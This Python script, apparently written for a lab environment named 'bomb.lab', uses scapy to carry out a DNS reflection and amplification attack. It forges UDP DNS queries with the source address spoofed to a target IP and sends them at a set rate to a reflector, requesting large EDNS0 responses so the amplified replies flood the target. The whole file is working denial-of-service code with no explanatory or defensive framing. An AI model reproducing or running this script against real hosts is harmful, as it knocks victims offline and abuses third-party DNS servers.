#!/usr/bin/env python3
import argparse
import random
import socket
import string
import struct
import sys
import time
import logging
from scapy.all import IP, UDP, DNS, DNSQR, DNSRR, send, conf

logging.basicConfig(level=logging.INFO, format="[%(asctime)s] %(levelname)s — %(message)s", datefmt="%H:%M:%S")
log = logging.getLogger("dnsbomb")

REFLECTOR_IP   = "172.30.0.3"
TARGET_IP      = "172.30.0.4"
ZONE           = "bomb.lab."

def run_attack(n_queries, rate_qps, edns0_size):
    domain = f"{''.join(random.choices(string.ascii_lowercase + string.digits, k=8))}.{ZONE}"
    interval = 1.0 / rate_qps
    log.info(f"Sending {n_queries} queries for '{domain}' at {rate_qps} QPS")
    for i in range(n_queries):
        pkt = IP(src=TARGET_IP, dst=REFLECTOR_IP)/UDP(sport=random.randint(1024, 65535), dport=53)/DNS(id=random.randint(1, 65535), rd=1, qd=DNSQR(qname=domain), ar=DNSRR(rrname=b"\x00", type=41, rclass=edns0_size))
        send(pkt, verbose=False)
        time.sleep(interval)
    log.info("Accumulation complete. Waiting for pulse...")
    time.sleep(3) # Adjusted for 2s hold

if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--queries", type=int, default=50)
    parser.add_argument("--rate", type=int, default=50)
    parser.add_argument("--edns0", type=int, default=4096)
    args = parser.parse_args()
    run_attack(args.queries, args.rate, args.edns0)
